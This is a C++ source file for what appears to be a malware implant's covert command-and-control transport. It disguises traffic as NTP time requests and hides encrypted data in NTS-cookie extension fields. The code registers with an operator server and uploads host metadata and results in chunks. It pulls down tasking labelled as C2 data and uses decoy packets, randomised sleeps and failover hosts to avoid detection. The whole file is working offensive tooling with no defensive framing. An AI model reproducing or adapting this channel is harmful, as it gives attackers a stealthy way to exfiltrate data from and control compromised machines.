#include "../common/CommunicationNamedPipes.h"
#include "crypto.h"

#include <atomic>
#include <cerrno>
#include <chrono>
#include <cstdint>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <thread>
#include <vector>

#include <arpa/inet.h>
#include <netdb.h>
#include <sys/socket.h>
#include <unistd.h>

namespace {

static constexpr int NTP_HEADER_SIZE = 48;
static constexpr uint16_t EXT_TYPE_NTS_COOKIE = 0x0304;
static constexpr uint32_t NTP_EPOCH_OFFSET = 2208988800UL;
static constexpr int SESSION_TOKEN_LEN = 4;
static constexpr int AEAD_NONCE_SIZE = 24;
static constexpr int AEAD_TAG_SIZE = 16;

static constexpr int CHUNK_HDR_SIZE = 7;
static constexpr int MAX_EXT_BODY = 1200;
static constexpr int MAX_AEAD_PAYLOAD = MAX_EXT_BODY - SESSION_TOKEN_LEN - AEAD_NONCE_SIZE - 2 - 1 - AEAD_TAG_SIZE;
static constexpr int MAX_CHUNK_DATA = MAX_AEAD_PAYLOAD - CHUNK_HDR_SIZE;
static constexpr int CHUNK_THRESHOLD = MAX_AEAD_PAYLOAD;

static constexpr uint8_t MSG_REGISTER    = 0x00;
static constexpr uint8_t MSG_DATA_UP     = 0x01;
static constexpr uint8_t MSG_DATA_DOWN   = 0x02;
static constexpr uint8_t MSG_HEARTBEAT   = 0x03;
static constexpr uint8_t MSG_ACK         = 0x04;
static constexpr uint8_t MSG_CHUNK_START = 0x05;
static constexpr uint8_t MSG_CHUNK       = 0x06;
static constexpr uint8_t MSG_CHUNK_END   = 0x07;

struct NtpConfig {
    std::string host;
    std::vector<std::string> hosts;
    int port = 123;
    std::vector<uint8_t> psk;
    int sleepMs = 5000;
    int sleepRandomMs = 5000;
    int extensionRatio = 40;
    int currentHost = 0;
    int consecutiveFailures = 0;
};

struct NtpCtx {
    int sock;
    struct sockaddr_in srv;
    NtpConfig *cfg;
    uint32_t session_token;
    uint8_t shared_secret[32];
    bool has_shared_secret;
    uint64_t nonce_counter;
};

void derive_key(const std::vector<uint8_t>& psk, uint32_t token, uint8_t key[32]) {
    std::vector<uint8_t> input(psk.size() + 4);
    memcpy(input.data(), psk.data(), psk.size());
    input[psk.size()]   = token & 0xff;
    input[psk.size()+1] = (token >> 8) & 0xff;
    input[psk.size()+2] = (token >> 16) & 0xff;
    input[psk.size()+3] = (token >> 24) & 0xff;
    sha256(input.data(), input.size(), key);
}

void xor_crypt(uint8_t* data, size_t len, const uint8_t key[32]) {
    for (size_t i = 0; i < len; i++)
        data[i] ^= key[i % 32];
}

uint64_t current_ntp_timestamp() {
    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    uint64_t sec = (uint64_t)ts.tv_sec + NTP_EPOCH_OFFSET;
    uint64_t frac = (uint64_t)((double)ts.tv_nsec / 1e9 * 4294967296.0);
    return (sec << 32) | (frac & 0xFFFFFFFFULL);
}

void build_ntp_client_header(uint8_t buf[NTP_HEADER_SIZE]) {
    memset(buf, 0, NTP_HEADER_SIZE);
    buf[0] = (0 << 6) | (4 << 3) | 3;
    buf[2] = 6;
    buf[3] = (uint8_t)-20;
    uint64_t ts = current_ntp_timestamp();
    for (int i = 0; i < 8; i++)
        buf[40 + i] = (ts >> (56 - i * 8)) & 0xff;
}

NtpConfig parse_config(const std::vector<uint8_t>& cfg) {
    NtpConfig config;
    const char* marker = "NTPCFG\0\0";
    size_t marker_len = 8;
    size_t pos = 0;
    bool found = false;

    for (size_t i = 0; i + marker_len <= cfg.size(); i++) {
        if (memcmp(&cfg[i], marker, marker_len) == 0) {
            pos = i + marker_len;
            found = true;
            break;
        }
    }

    if (!found) {
        std::string s(cfg.begin(), cfg.end());
        size_t sep = s.rfind(':');
        if (sep != std::string::npos) {
            config.host = s.substr(0, sep);
            config.port = atoi(s.substr(sep + 1).c_str());
        }
        return config;
    }

    if (pos + 5 > cfg.size()) return config;
    pos++;
    uint32_t parent_len = cfg[pos] | (cfg[pos+1]<<8) | (cfg[pos+2]<<16) | (cfg[pos+3]<<24);
    pos += 4;
    size_t end = pos + parent_len;
    if (end > cfg.size()) end = cfg.size();

    while (pos + 5 <= end) {
        uint8_t tlv_type = cfg[pos++];
        uint32_t tlv_len = cfg[pos] | (cfg[pos+1]<<8) | (cfg[pos+2]<<16) | (cfg[pos+3]<<24);
        pos += 4;
        if (pos + tlv_len > end) break;

        switch (tlv_type) {
            case 0x01:
                config.host = std::string((const char*)&cfg[pos], tlv_len);
                break;
            case 0x02:
                if (tlv_len == 4)
                    config.port = cfg[pos] | (cfg[pos+1]<<8) | (cfg[pos+2]<<16) | (cfg[pos+3]<<24);
                break;
            case 0x03:
                config.psk.assign(&cfg[pos], &cfg[pos] + tlv_len);
                break;
            case 0x04:
                if (tlv_len == 4)
                    config.sleepMs = cfg[pos] | (cfg[pos+1]<<8) | (cfg[pos+2]<<16) | (cfg[pos+3]<<24);
                break;
            case 0x05:
                if (tlv_len == 4)
                    config.sleepRandomMs = cfg[pos] | (cfg[pos+1]<<8) | (cfg[pos+2]<<16) | (cfg[pos+3]<<24);
                break;
            case 0x06:
                if (tlv_len == 4)
                    config.extensionRatio = cfg[pos] | (cfg[pos+1]<<8) | (cfg[pos+2]<<16) | (cfg[pos+3]<<24);
                break;
            case 0x07: {
                std::string alt((const char*)&cfg[pos], tlv_len);
                size_t start = 0;
                while (start < alt.size()) {
                    size_t comma = alt.find(',', start);
                    if (comma == std::string::npos) comma = alt.size();
                    if (comma > start)
                        config.hosts.push_back(alt.substr(start, comma - start));
                    start = comma + 1;
                }
                break;
            }
        }
        pos += tlv_len;
    }
    if (!config.host.empty()) {
        config.hosts.insert(config.hosts.begin(), config.host);
    }
    config.currentHost = 0;
    config.consecutiveFailures = 0;
    return config;
}

void failover_next(NtpConfig &config, struct sockaddr_in &srv) {
    if (config.hosts.size() <= 1) return;
    config.currentHost = (config.currentHost + 1) % (int)config.hosts.size();
    inet_pton(AF_INET, config.hosts[config.currentHost].c_str(), &srv.sin_addr);
}

int ntp_send_plain(NtpCtx *ctx) {
    uint8_t pkt[NTP_HEADER_SIZE];
    build_ntp_client_header(pkt);
    sendto(ctx->sock, pkt, NTP_HEADER_SIZE, 0,
           (struct sockaddr*)&ctx->srv, sizeof(ctx->srv));
    uint8_t recv_buf[512];
    struct sockaddr_in from;
    socklen_t from_len = sizeof(from);
    int r = recvfrom(ctx->sock, recv_buf, sizeof(recv_buf), 0,
             (struct sockaddr*)&from, &from_len);
    if (r <= 0) {
        ctx->cfg->consecutiveFailures++;
        if (ctx->cfg->consecutiveFailures >= 3 && ctx->cfg->hosts.size() > 1)
            failover_next(*ctx->cfg, ctx->srv);
    } else {
        ctx->cfg->consecutiveFailures = 0;
    }
    return 0;
}

// Returns response payload (caller owns), sets out_rtype and out_rplen
std::vector<uint8_t> ntp_send_ext(NtpCtx *ctx, uint8_t msg_type,
                                   const uint8_t *payload, uint32_t payload_len,
                                   uint8_t &out_rtype, int &out_rplen) {
    std::vector<uint8_t> ext_body;
    out_rtype = 0;
    out_rplen = 0;

    if (ctx->has_shared_secret) {
        uint32_t pt_len = 1 + payload_len;
        std::vector<uint8_t> plaintext(pt_len);
        plaintext[0] = msg_type;
        if (payload && payload_len > 0)
            memcpy(plaintext.data() + 1, payload, payload_len);

        uint8_t nonce[AEAD_NONCE_SIZE] = {};
        for (int i = 0; i < 8; i++) nonce[i] = (uint8_t)(ctx->nonce_counter >> (i*8));
        ctx->nonce_counter += 2;

        uint8_t aad[4];
        aad[0] = ctx->session_token & 0xff;
        aad[1] = (ctx->session_token >> 8) & 0xff;
        aad[2] = (ctx->session_token >> 16) & 0xff;
        aad[3] = (ctx->session_token >> 24) & 0xff;

        std::vector<uint8_t> ciphertext(pt_len);
        uint8_t tag[AEAD_TAG_SIZE];
        xchacha20_poly1305_encrypt(ctx->shared_secret, nonce, aad, 4,
                                    plaintext.data(), pt_len, ciphertext.data(), tag);

        uint16_t aead_data_len = (uint16_t)(pt_len + AEAD_TAG_SIZE);
        uint32_t ext_body_len = SESSION_TOKEN_LEN + AEAD_NONCE_SIZE + 2 + pt_len + AEAD_TAG_SIZE;
        ext_body.resize(ext_body_len, 0);

        memcpy(ext_body.data(), aad, 4);
        memcpy(ext_body.data() + 4, nonce, AEAD_NONCE_SIZE);
        ext_body[28] = aead_data_len & 0xff;
        ext_body[29] = (aead_data_len >> 8) & 0xff;
        memcpy(ext_body.data() + 30, ciphertext.data(), pt_len);
        memcpy(ext_body.data() + 30 + pt_len, tag, AEAD_TAG_SIZE);
    } else {
        std::vector<uint8_t> encrypted;
        if (payload && payload_len > 0) {
            encrypted.assign(payload, payload + payload_len);
            uint8_t key[32];
            derive_key(ctx->cfg->psk, ctx->session_token, key);
            xor_crypt(encrypted.data(), encrypted.size(), key);
        }

        uint32_t ext_body_len = SESSION_TOKEN_LEN + 1 + (uint32_t)encrypted.size();
        ext_body.resize(ext_body_len, 0);
        ext_body[0] = ctx->session_token & 0xff;
        ext_body[1] = (ctx->session_token >> 8) & 0xff;
        ext_body[2] = (ctx->session_token >> 16) & 0xff;
        ext_body[3] = (ctx->session_token >> 24) & 0xff;
        ext_body[4] = msg_type;
        if (!encrypted.empty())
            memcpy(ext_body.data() + 5, encrypted.data(), encrypted.size());
    }

    int padded = ((int)ext_body.size() + 4 + 3) & ~3;
    if (padded < 28) padded = 28;

    std::vector<uint8_t> pkt(NTP_HEADER_SIZE + padded, 0);
    build_ntp_client_header(pkt.data());
    uint8_t *ext = pkt.data() + NTP_HEADER_SIZE;
    ext[0] = (EXT_TYPE_NTS_COOKIE >> 8) & 0xff;
    ext[1] = EXT_TYPE_NTS_COOKIE & 0xff;
    ext[2] = (padded >> 8) & 0xff;
    ext[3] = padded & 0xff;
    memcpy(ext + 4, ext_body.data(), ext_body.size());

    sendto(ctx->sock, pkt.data(), pkt.size(), 0,
           (struct sockaddr*)&ctx->srv, sizeof(ctx->srv));

    uint8_t recv_buf[2048];
    struct sockaddr_in from;
    socklen_t from_len = sizeof(from);
    ssize_t received = recvfrom(ctx->sock, recv_buf, sizeof(recv_buf), 0,
                                 (struct sockaddr*)&from, &from_len);

    if (received <= NTP_HEADER_SIZE + 8) {
        ctx->cfg->consecutiveFailures++;
        if (ctx->cfg->consecutiveFailures >= 3 && ctx->cfg->hosts.size() > 1)
            failover_next(*ctx->cfg, ctx->srv);
        return {};
    }
    ctx->cfg->consecutiveFailures = 0;

    uint8_t *rext = recv_buf + NTP_HEADER_SIZE;
    uint16_t etype = ((uint16_t)rext[0] << 8) | rext[1];
    uint16_t flen = ((uint16_t)rext[2] << 8) | rext[3];
    if (etype != EXT_TYPE_NTS_COOKIE || flen < 9 || flen > (uint16_t)(received - NTP_HEADER_SIZE))
        return {};

    uint8_t *rbody = rext + 4;
    int rbody_len = flen - 4;

    if (ctx->has_shared_secret && rbody_len >= (int)(SESSION_TOKEN_LEN + AEAD_NONCE_SIZE + 2 + 1 + AEAD_TAG_SIZE)) {
        uint8_t *rnonce = rbody + SESSION_TOKEN_LEN;
        uint16_t aead_len = (uint16_t)rbody[28] | ((uint16_t)rbody[29] << 8);
        uint8_t *rct = rbody + SESSION_TOKEN_LEN + AEAD_NONCE_SIZE + 2;
        int rct_len = aead_len - AEAD_TAG_SIZE;
        uint8_t *rtag = rct + rct_len;

        if (rct_len < 1) return {};

        uint8_t aad[4];
        memcpy(aad, rbody, 4);

        std::vector<uint8_t> rplain(rct_len);
        if (xchacha20_poly1305_decrypt(ctx->shared_secret, rnonce, aad, 4,
                                        rct, rct_len, rtag, rplain.data()) != 0) {
            return {};
        }

        out_rtype = rplain[0];
        int rplen = rct_len - 1;
        out_rplen = rplen;
        if (rplen > 0) {
            return std::vector<uint8_t>(rplain.begin() + 1, rplain.end());
        }
        return {};
    } else {
        uint8_t rtype = rbody[4];
        int rplen = rbody_len - 5;
        out_rtype = rtype;
        out_rplen = rplen;
        if (rplen > 0) {
            std::vector<uint8_t> rpayload(rbody + 5, rbody + 5 + rplen);
            uint8_t rkey[32];
            derive_key(ctx->cfg->psk, ctx->session_token, rkey);
            xor_crypt(rpayload.data(), rpayload.size(), rkey);
            return rpayload;
        }
        return {};
    }
}

int ntp_send_chunked(NtpCtx *ctx, uint8_t orig_msg_type,
                     const uint8_t *data, uint32_t data_len,
                     bool &registered,
                     uint8_t *out_last_rtype = nullptr, int *out_last_rplen = nullptr,
                     std::vector<uint8_t> *out_last_resp = nullptr) {
    uint16_t chunk_id;
    random_bytes((uint8_t*)&chunk_id, 2);

    uint32_t offset = 0;
    uint16_t seq_no = 0;
    while (offset < data_len) {
        uint32_t remaining = data_len - offset;
        uint32_t chunk_data_len = remaining > (uint32_t)MAX_CHUNK_DATA ? (uint32_t)MAX_CHUNK_DATA : remaining;
        bool is_last = (offset + chunk_data_len >= data_len);
        bool is_first = (seq_no == 0);

        uint32_t chunk_payload_len = CHUNK_HDR_SIZE + chunk_data_len;
        std::vector<uint8_t> chunk_payload(chunk_payload_len);
        chunk_payload[0] = (chunk_id >> 8) & 0xff;
        chunk_payload[1] = chunk_id & 0xff;
        chunk_payload[2] = (seq_no >> 8) & 0xff;
        chunk_payload[3] = seq_no & 0xff;
        chunk_payload[4] = orig_msg_type;
        chunk_payload[5] = (chunk_data_len >> 8) & 0xff;
        chunk_payload[6] = chunk_data_len & 0xff;
        memcpy(chunk_payload.data() + CHUNK_HDR_SIZE, data + offset, chunk_data_len);

        uint8_t chunk_type;
        if (is_first) chunk_type = MSG_CHUNK_START;
        else if (is_last) chunk_type = MSG_CHUNK_END;
        else chunk_type = MSG_CHUNK;

        uint8_t rtype = 0;
        int rplen = 0;
        auto resp = ntp_send_ext(ctx, chunk_type, chunk_payload.data(), chunk_payload_len, rtype, rplen);

        if (rtype == MSG_ACK && !registered) registered = true;

        if (is_last) {
            if (out_last_rtype) *out_last_rtype = rtype;
            if (out_last_rplen) *out_last_rplen = rplen;
            if (out_last_resp) *out_last_resp = resp;
        }

        offset += chunk_data_len;
        seq_no++;

        if (!is_last && (seq_no % 2 == 0)) {
            ntp_send_plain(ctx);
            std::this_thread::sleep_for(std::chrono::milliseconds(50 + (seq_no * 17) % 150));
        } else {
            std::this_thread::sleep_for(std::chrono::milliseconds(20 + (seq_no * 13) % 80));
        }
    }
    return 0;
}

void serve_ntp(CommunicationNamedPipes& pipe, NtpConfig& config) {
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (sock < 0) return;

    struct sockaddr_in server_addr;
    memset(&server_addr, 0, sizeof(server_addr));
    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(config.port);
    inet_pton(AF_INET, config.host.c_str(), &server_addr.sin_addr);

    struct timeval tv;
    tv.tv_sec = 10;
    tv.tv_usec = 0;
    setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));

    uint32_t session_token;
    random_bytes((uint8_t*)&session_token, 4);

    NtpCtx ctx;
    ctx.sock = sock;
    ctx.srv = server_addr;
    ctx.cfg = &config;
    ctx.session_token = session_token;
    ctx.has_shared_secret = false;
    ctx.nonce_counter = 0;
    memset(ctx.shared_secret, 0, 32);

    uint8_t agent_priv[32], agent_pub[32];
    random_bytes(agent_priv, 32);
    x25519_scalarmult_base(agent_pub, agent_priv);

    bool registered = false;
    int cycle = 0;
    std::vector<uint8_t> chunk_assembly;
    uint8_t chunk_orig_type = 0;

    auto handle_server_response = [&](uint8_t rtype, int rplen, std::vector<uint8_t>& resp) {
        if (rtype == MSG_ACK && !registered) registered = true;
        if (rtype == MSG_DATA_DOWN && rplen > 0 && !resp.empty()) {
            if (!registered) registered = true;
            pipe.newDataFromC2(resp);
        }
        if (rtype == MSG_CHUNK_START && rplen >= CHUNK_HDR_SIZE && !resp.empty()) {
            uint16_t data_len = ((uint16_t)resp[5] << 8) | resp[6];
            chunk_orig_type = resp[4];
            int end = std::min((int)(CHUNK_HDR_SIZE + data_len), (int)resp.size());
            chunk_assembly.assign(resp.begin() + CHUNK_HDR_SIZE, resp.begin() + end);
        }
        if (rtype == MSG_CHUNK && rplen >= CHUNK_HDR_SIZE && !resp.empty()) {
            uint16_t data_len = ((uint16_t)resp[5] << 8) | resp[6];
            int end = std::min((int)(CHUNK_HDR_SIZE + data_len), (int)resp.size());
            chunk_assembly.insert(chunk_assembly.end(), resp.begin() + CHUNK_HDR_SIZE, resp.begin() + end);
        }
        if (rtype == MSG_CHUNK_END && rplen >= CHUNK_HDR_SIZE && !resp.empty()) {
            uint16_t data_len = ((uint16_t)resp[5] << 8) | resp[6];
            int end = std::min((int)(CHUNK_HDR_SIZE + data_len), (int)resp.size());
            chunk_assembly.insert(chunk_assembly.end(), resp.begin() + CHUNK_HDR_SIZE, resp.begin() + end);
            if (chunk_orig_type == MSG_DATA_DOWN && !chunk_assembly.empty()) {
                pipe.newDataFromC2(chunk_assembly);
            }
            chunk_assembly.clear();
        }
    };

    /* Cache metadata from first call — only poll results in loop */
    std::vector<uint8_t> cached_metadata = pipe.getMetadata();
    if (!pipe.isConnected()) return;
    { auto ka = pipe.getDataToSend(); } /* keepalive */

    while (pipe.isConnected()) {
        std::vector<uint8_t> metadata = cached_metadata;
        std::vector<uint8_t> data_to_send = pipe.getDataToSend();

        std::vector<uint8_t> payload;
        uint8_t msg_type;

        if (!registered && !metadata.empty()) {
            msg_type = MSG_REGISTER;
            payload.resize(32 + metadata.size());
            memcpy(payload.data(), agent_pub, 32);
            memcpy(payload.data() + 32, metadata.data(), metadata.size());
        } else if (!data_to_send.empty() && !metadata.empty()) {
            msg_type = MSG_DATA_UP;
            uint32_t meta_len = (uint32_t)metadata.size();
            payload.resize(4 + metadata.size() + data_to_send.size());
            payload[0] = meta_len & 0xff;
            payload[1] = (meta_len >> 8) & 0xff;
            payload[2] = (meta_len >> 16) & 0xff;
            payload[3] = (meta_len >> 24) & 0xff;
            memcpy(payload.data() + 4, metadata.data(), metadata.size());
            memcpy(payload.data() + 4 + metadata.size(), data_to_send.data(), data_to_send.size());
        } else {
            msg_type = MSG_HEARTBEAT;
        }

        if (msg_type == MSG_HEARTBEAT) {
            int plain_threshold = 5 - ((config.extensionRatio * 5 + 50) / 100);
            if (cycle % 5 < plain_threshold) {
                ntp_send_plain(&ctx);
            } else {
                bool burst;
                do {
                    uint8_t rtype = 0;
                    int rplen = 0;
                    auto resp = ntp_send_ext(&ctx, MSG_HEARTBEAT, nullptr, 0, rtype, rplen);
                    handle_server_response(rtype, rplen, resp);
                    burst = (rtype == MSG_CHUNK_START || rtype == MSG_CHUNK);
                    if (burst) std::this_thread::sleep_for(std::chrono::milliseconds(50));
                } while (burst);
            }
        } else if (!payload.empty() && (int)payload.size() > CHUNK_THRESHOLD) {
            uint8_t cr = 0; int crp = 0;
            std::vector<uint8_t> cresp;
            ntp_send_chunked(&ctx, msg_type, payload.data(), (uint32_t)payload.size(), registered, &cr, &crp, &cresp);
            handle_server_response(cr, crp, cresp);
        } else if (!payload.empty()) {
            uint8_t rtype = 0;
            int rplen = 0;
            auto resp = ntp_send_ext(&ctx, msg_type, payload.data(), (uint32_t)payload.size(),
                                      rtype, rplen);

            if (msg_type == MSG_REGISTER && rtype == MSG_ACK && rplen >= 32 && !resp.empty()) {
                x25519_scalarmult(ctx.shared_secret, agent_priv, resp.data());
                ctx.has_shared_secret = true;
                ctx.nonce_counter = 0;
                registered = true;
            } else {
                handle_server_response(rtype, rplen, resp);
            }
        }

        /* Result drain: poll pipe multiple times to catch all pending results */
        {
            int consec_empty = 0;
            for (int rpoll = 0; rpoll < 10 && pipe.isConnected(); rpoll++) {
                std::this_thread::sleep_for(std::chrono::milliseconds(300));
                auto extra = pipe.getDataToSend();
                if (!extra.empty()) {
                    consec_empty = 0;
                    uint32_t ml = (uint32_t)cached_metadata.size();
                    std::vector<uint8_t> up(4 + cached_metadata.size() + extra.size());
                    up[0] = ml & 0xff; up[1] = (ml >> 8) & 0xff;
                    up[2] = (ml >> 16) & 0xff; up[3] = (ml >> 24) & 0xff;
                    memcpy(up.data()+4, cached_metadata.data(), cached_metadata.size());
                    memcpy(up.data()+4+cached_metadata.size(), extra.data(), extra.size());

                    if ((int)up.size() > CHUNK_THRESHOLD) {
                        uint8_t cr = 0; int crp = 0;
                        std::vector<uint8_t> cresp;
                        ntp_send_chunked(&ctx, MSG_DATA_UP, up.data(), (uint32_t)up.size(), registered, &cr, &crp, &cresp);
                        handle_server_response(cr, crp, cresp);
                    } else {
                        uint8_t rt2 = 0; int rp2 = 0;
                        auto rsp2 = ntp_send_ext(&ctx, MSG_DATA_UP, up.data(), (uint32_t)up.size(), rt2, rp2);
                        handle_server_response(rt2, rp2, rsp2);
                    }
                    continue;
                }
                consec_empty++;
                if (consec_empty >= 4) break;
            }
        }

        uint32_t sleep_ms = config.sleepMs;
        if (config.sleepRandomMs > 0) {
            uint32_t rand_val;
            random_bytes((uint8_t*)&rand_val, 4);
            sleep_ms += rand_val % config.sleepRandomMs;
        }
        std::this_thread::sleep_for(std::chrono::milliseconds(sleep_ms));
        cycle++;
    }

    ::close(sock);
}

} // namespace

extern "C" void run(char* pipeNameRead, char* pipeNameWrite) {
    if (!pipeNameRead || !pipeNameWrite) return;
    try {
        CommunicationNamedPipes pipe(pipeNameRead, pipeNameWrite, nullptr);
        const std::vector<uint8_t> configuration = pipe.connect();
        if (!pipe.isConnected()) return;

        NtpConfig config = parse_config(configuration);
        if (config.host.empty() || config.psk.empty()) return;

        serve_ntp(pipe, config);
    } catch (...) {
    }
}
